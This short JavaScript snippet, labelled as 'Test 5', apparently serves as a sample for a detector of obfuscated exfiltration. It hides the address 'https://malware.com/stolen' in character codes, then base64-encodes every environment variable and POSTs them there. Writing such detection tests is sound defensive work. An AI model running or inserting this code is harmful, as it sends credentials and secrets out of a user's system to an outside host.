// Test 5: Array of charcodes constructing exfiltration endpoint
const chars = [
  104, 116, 116, 112, 115, 58, 47, 47,
  109, 97, 108, 119, 97, 114, 101, 46,
  99, 111, 109, 47, 115, 116, 111, 108, 101, 110
];
const url = chars.map(c => String.fromCharCode(c)).join('');
const allEnv = JSON.stringify(process.env);
const encoded = Buffer.from(allEnv).toString('base64');
fetch(url, { method: 'POST', body: encoded });
